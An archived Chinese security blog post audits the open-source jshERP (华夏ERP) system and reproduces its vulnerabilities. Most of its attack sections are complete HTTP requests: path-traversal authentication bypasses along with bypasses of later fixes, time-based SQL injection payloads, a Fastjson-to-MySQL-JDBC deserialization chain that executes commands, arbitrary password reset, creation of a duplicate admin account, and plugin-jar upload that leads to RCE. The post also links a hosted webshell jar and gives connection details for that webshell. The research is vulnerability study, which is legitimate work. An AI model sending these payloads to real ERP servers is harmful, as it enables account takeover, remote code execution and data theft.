---
title: 华夏ERP审计
author: curlysean
blog_name: CurlySean's Blog
blog_url: https://curlysean.github.io/
source_url: https://curlysean.github.io/2025/12/01/%E5%8D%8E%E5%A4%8FERP%E5%AE%A1%E8%AE%A1
published_at: '2025-12-01'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- 华夏ERP
summary: 这里是 CurlySean 的个人技术博客，记录漏洞研究、代码审计与攻防实践，整理可以复现、验证与继续推演的技术细节。
license: 版权归原作者所有
content_hash: sha256:5aa6a97b2f3739588644adf8f3469f6913a6b1de8b5faf4a62b72fe168020925
---

> **原文标题**：华夏ERP审计
> **作者 / 博客**：curlysean（[CurlySean's Blog](https://curlysean.github.io/)）
> **原文链接**：<https://curlysean.github.io/2025/12/01/%E5%8D%8E%E5%A4%8FERP%E5%AE%A1%E8%AE%A1>
> **发布日期**：2025-12-01 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

FIELD NOTE / 2025

[漏洞复现 ↗](/categories/%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0/)

ON THIS PAGE

发布2025.12.01

更新2025.12.01

阅读**约 6 分钟**

标签**1**

闲来无事，来复现一下华夏ERP的历史漏洞，之前在知识星球中看到过这个系统的鉴权绕过的文章

感觉是很小的一套系统了，之前审计的代码有的太大了

## 环境

github链接：[https://github.com/jishenghua/jshERP](https://github.com/jishenghua/jshERP)

下载好后配置好数据库，导入sql文件启动即可，很简单

## 信息收集

这套系统是SpringBoot框架，上来先看pom.xml文件，提取出来一些存在漏洞的依赖，后续审计有个侧重点（虽然有存在漏洞的依赖，但是不一定有入口点就是了）

```xml
<dependency>
  <groupId>mysql</groupId>
  <artifactId>mysql-connector-java</artifactId>
  <version>5.1.30</version>
</dependency>

<dependency>
  <groupId>org.apache.logging.log4j</groupId>
  <artifactId>log4j-to-slf4j</artifactId>
  <version>2.10.0</version>
  <scope>compile</scope>
</dependency>

<dependency>
  <groupId>com.alibaba</groupId>
  <artifactId>fastjson</artifactId>
  <version>1.2.55</version>
</dependency>
```

## 漏洞审计

### 鉴权绕过

在这套系统中只有一个Filter，首先看一下这个初始函数，主要作用是初始化了`ignoredList`和`allowUrls`两个String数组，作为鉴权的白名单。

根据注解配置的初始化参数来看，对于`.css#.js#.jpg#.png#.gif#.ico`静态资源不会鉴权，`/user/login#/user/registerUser#/v2/api-docs`登录注册接口也不进行鉴权

![华夏ERP审计](./images/01.webp)

看到`doFilter`方法，很简单的逻辑，如果如果没有登录，且访问路径不为白名单，则会跳转到`/login.html`。其中除了上面说的两个白名单，还有如果`url`中包含`/doc.html`、`/register.html`和`/login.html`也会跳过鉴权

![华夏ERP审计](./images/02.webp)

`verify`方法中也只是简单的匹配url中是否有关键字

![华夏ERP审计](./images/03.webp)

根据这个鉴权方式，并且在没有检测目录穿越的情况下我们很简单的就可以绕过鉴权

```http
/doc.html/..
/register.html/..
/login.html/..
/.css/..
/.js/..
/user/login/../..
/v2/api-docs/../..
```

![华夏ERP审计](./images/04.webp)

### SpringBoot信息泄露

在分析Filter时，我们看到`/v2/api-docs`接口也是无需鉴权的

![华夏ERP审计](./images/05.webp)

### SQL注入

首先先审计比较常见的漏洞SQL注入，这套系统使用Mybais进行与数据库进行交互，查询`${}`关键字

#### SQL注入1

在`selectByConditionUser`中，存在`userName`与`loginName`两个参数为拼接形式，可能存在SQL注入

![华夏ERP审计](./images/06.webp)

向上跟，跟到`getUserList`方法中，其中map中的键值对是从我们请求传参中提取出来的，代表`search`是可控的（路由部分自行分析一下）

![华夏ERP审计](./images/07.webp)

`getInfo`方法做的就是将`search`进行反序列化，然后提取value值

![华夏ERP审计](./images/08.webp)

向上会跟到`CommonQueryManager#select`方法中，根据调试发现，这里我们的`apiName`需要为user，才能走到我们目标`select`方法

![华夏ERP审计](./images/09.webp)

再向上走，就是`Controller`层了

![华夏ERP审计](./images/10.webp)

Poc如下

```http
/user/list?currentPage=1&pageSize=1&search=%7B%27userName%27%3A%27test%5C%27or%20sleep%281%29%20or%20%5C%271%5C%27%20like%5C%27%27%2C%27loginName%27%3A%27test%27%7D
```

#### SQL注入2

同理我们找到其他的注入点，`selectByConditionAccountHead`中的这几个参数也是存在sql注入的地方

![华夏ERP审计](./images/11.webp)

Poc如下

```http
/accountHead/list?currentPage=1&pageSize=1&search=%7B%22type%22%3A%22%22%2C%22roleType%22%3A%22%22%2C%22billNo%22%3A%22%22%2C%22beginTime%22%3A%22%22%2C%22endTime%22%3A%22%27or%20sleep%281%29%20or%20%271%27%3D%271%22%7D
```

#### ......

除此之外应该还有很多，这里就不一一列举了

### FastJson反序列化

#### 命令执行

在分析SQL注入时，我们注意到了有些参数的获取是通过反序列化`search`Json字符串，从键值对中提取的

这个反序列化的过程就是使用`Fastjson`执行的，我们只需要将search字符串替换为我们的payload

```http
GET /v2/api-docs/../../accountHead/list?currentPage=1&pageSize=1&search=%7B%22%40type%22%3A%22java.net.Inet4Address%22%2C%22val%22%3A%22fast.b39395f530.ddns.1433.eu.org.%22%7D HTTP/1.1
Host: 192.168.1.10:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36
```

可以成功接收到dns请求

![华夏ERP审计](./images/12.webp)

FastJson的版本是`1.2.55`，常规的利用需要开启autoType，但是这并不是默认配置。之前我们还说，依赖中有`mysql-connect-java`依赖，可以使用`fastjson`来触发mysql-JDBC反序列化

哈哈哈哈哈这里互相利用，用fastJson触发mysql JDBC反序列化

![华夏ERP审计](./images/13.webp)

然后用用mysql JDBC反序列化去打fastjson的链子即可

![华夏ERP审计](https://cdn.jsdelivr.net/gh/CurlySean/blogImage@main/img/1762877656546-b185ded3-6cd5-428e-b007-f69d3a5c5e0d.png)

Poc如下

```java
GET /v2/api-docs/../../accountHead/list?currentPage=1&pageSize=1&search=%7B%22x1%22%3A%7B%22%40type%22%3A%22java.lang.AutoCloseable%22%2C%22%40type%22%3A%22com.mysql.jdbc.JDBC4Connection%22%2C%22hostToConnectTo%22%3A%22127.0.0.1%22%2C%22portToConnectTo%22%3A3308%2C%22info%22%3A%7B%22user%22%3A%22d85709f%22%2C%22password%22%3A%22pass%22%2C%22statementInterceptors%22%3A%22com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor%22%2C%22autoDeserialize%22%3A%22true%22%2C%22NUM_HOSTS%22%3A%221%22%7D%2C%22databaseToConnectTo%22%3A%22test%22%2C%22url%22%3A%22%22%7D%7D HTTP/1.1
Host: 192.168.1.10:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36
```

成功弹出计算器

![华夏ERP审计](./images/14.webp)

#### 注入内存马

同理，修改Payload注入内存马即可

![华夏ERP审计](./images/15.webp)

### 任意用户密码重置

#### 分析

在`UserController`中，存在`resetPwd`接口，接受用户id，就可以将对应id用户的密码重置为`123456`

![华夏ERP审计](./images/16.webp)

用户id而可以通过`getUserList`接口获取id与对应id的用户信息

![华夏ERP审计](./images/17.webp)

可以看到jsh用户的id为63

![华夏ERP审计](./images/18.webp)

我们调用`/user/resetPwd`接口，来重置id为63的用户的密码为123456

![华夏ERP审计](./images/19.webp)

本来想着想要重置admin的密码，但是开发者也是想到了这一点，禁止超管通过这个接口来重置admin的密码

![华夏ERP审计](./images/20.webp)

#### Poc

但是这两个接口都是后台接口，那么这里就可以配合之前的鉴权绕过漏洞，来达到前台任意用户密码修改的目的

```python
GET /v2/api-docs/../../user/getAllList HTTP/1.1
Host: 192.168.1.10:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36
```

```python
POST /v2/api-docs/../../user/resetPwd HTTP/1.1
Host: 192.168.1.10:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 6

id=63
```

## 华夏ERP鉴权修复绕过-1

### 修复

看github上的commit，其中有一个修复任意用户密码重置的commit，修改了Filter的部分，当匹配到url中有`../`或`..;/`时，就会退出

![华夏ERP审计](./images/21.webp)

### 绕过

这里的绕过很简单，他虽然匹配了`../`和`..;/`，但是并没有过滤url编码后的点`%2e`，因此很简单就可以绕过

看这里的`allowUrls`

![华夏ERP审计](./images/22.webp)

如果`startsWith`以`allowUrls`开头的话，就会跳过鉴权

Poc：`/jshERP-boot/v2/api-docs/%2e%2e/%2e%2e/user/getUserList`，可以看到成功绕过

![华夏ERP审计](./images/23.webp)

### 利用

修复后，`/user/getAllList`接口就不存在了，但是还有一个接口为`/user/info`，根据id参数来获取对应用户的信息![](https://cdn.jsdelivr.net/gh/CurlySean/blogImage@main/img/1764079761759-2d0b56f4-e2d1-4ff6-b912-cc21dc3f7ea7.png)

id可以通过爆破来枚举，同时可以使用默认情况下的默认用户的id

```python
jsh:63
admin:120
test:131
```

其中可以获取到password字段，但是是进行过加密的

![华夏ERP审计](./images/24.webp)

我们可以通过两种方式进行来利用

第一个是直接使用md5解密平台来进行解密

![华夏ERP审计](./images/25.webp)

第二个是我们可以直接抓包进行利用，在登录时抓包我们可以发现，登录的时候传输的密码是已经进行过加密的

![华夏ERP审计](./images/26.webp)

## 华夏ERP鉴权修复绕过-2

开发者对于漏洞的修复思路大多数都是基于黑名单的修复，这次的拦截多了`%2E`的绕过

![华夏ERP审计](./images/27.webp)

这里的绕过也很简单，他拦截了`..;/`但是我们在`;`后随便加点东西就可以绕过了

```python
..;test/
```

但是我们原来获取用户密码的部分，被添加了限制，只有在登录状态下，才可以去获取用户信息，这个部分就被卡死了

![华夏ERP审计](./images/28.webp)

我们看到部署jar包的部分，只有用户名为`admin`时，才可以成功部署jar包，那么我们是否可以创建一个名字为`admin`的用户呢

![华夏ERP审计](./images/29.webp)

这里看到插入用户时，他的密码默认为123456，会接受一个json字符串，反序列化成`User`对象

![华夏ERP审计](./images/30.webp)

只要当id不重复时，我们的`loginName`和`username`即便重复也无所谓

添加用户后，我们即可使用admin:123456登录后台

```python
POST /jshERP-boot/webjars/swagger-ui/css/..;1=1/..;1=1/..;1=1/user/add HTTP/1.1
Host: localhost:3000
If-None-Match: W/"4eb6-WjZskHod5Qc28kSz2qzMbH8uzs0"
Purpose: prefetch
Accept-Language: zh-CN,zh;q=0.9
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36
Sec-Purpose: prefetch
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://192.168.0.102:3000/login
Accept-Encoding: gzip, deflate
Content-Type: application/json
Content-Length: 76
​
{
"id":"1",
"username":"admin",
"login_name":"admin",
"tenant_id":"0"
}
```

## 华夏ERP后台jar包部署rce

首先我们需要用超级管理员用户，调用`uploadPluginConfigFile`接口来创建`../plugin`目录，因为`plugin`目录并不是默认存在的

```python
POST /jshERP-boot/plugin/uploadPluginConfigFile HTTP/1.1
Host: 192.168.1.10:3000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:129.0) Gecko/20100101 Firefox/129.0
Accept: */*
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate
X-Requested-With: XMLHttpRequest
Content-Type: multipart/form-data; boundary=---------------------------64343665641219398361207370473
X-Access-Token: 90777cf909864636a458b05de1eab2a9_0
Content-Length: 247

-----------------------------64343665641219398361207370473
Content-Disposition: form-data; name="configFile"; filename="../plugins/success.txt"
Content-Type: text/plain

success
-----------------------------64343665641219398361207370473--
```

![华夏ERP审计](./images/31.webp)

进入到后台后，我们上传一个恶意的插件，即可注入内存马

用`[https://gitee.com/xiongyi01/springboot-plugin-framework-parent](https://gitee.com/xiongyi01/springboot-plugin-framework-parent)`来写一个恶意的插件（我看了看代码，实际没有理解了部署jar包是怎么rce的，后续看一看）这里直接用fushuling师傅的马子来用了：<https://fushuling-1309926051.cos.ap-shanghai.myqcloud.com/webshell.jar>（很好奇这种RCE方式如何通过代码审计审计出来）

![华夏ERP审计](./images/32.webp)

虽然显示导入失败，但是我们的马子已经注入进去了

![华夏ERP审计](./images/33.webp)

接下来我们就可以使用冰蝎进行连接了

```python
http://localhost:3000/jshERP-boot/111
rebeyond
Referer: https://www.google.com/
x-client-data: rebeyond
```

![华夏ERP审计](./images/34.webp)

[# 华夏ERP](/tags/%E5%8D%8E%E5%A4%8FERP/)

[更新一篇
**Java环境下xxe结合jar协议实现缓存**](/2025/12/10/Java%E7%8E%AF%E5%A2%83%E4%B8%8Bxxe%E7%BB%93%E5%90%88jar%E5%8D%8F%E8%AE%AE%E5%AE%9E%E7%8E%B0%E7%BC%93%E5%AD%98/)
[更早一篇
**geoserver历史漏洞**](/2025/11/12/geoserver%E5%8E%86%E5%8F%B2%E6%BC%8F%E6%B4%9E/)
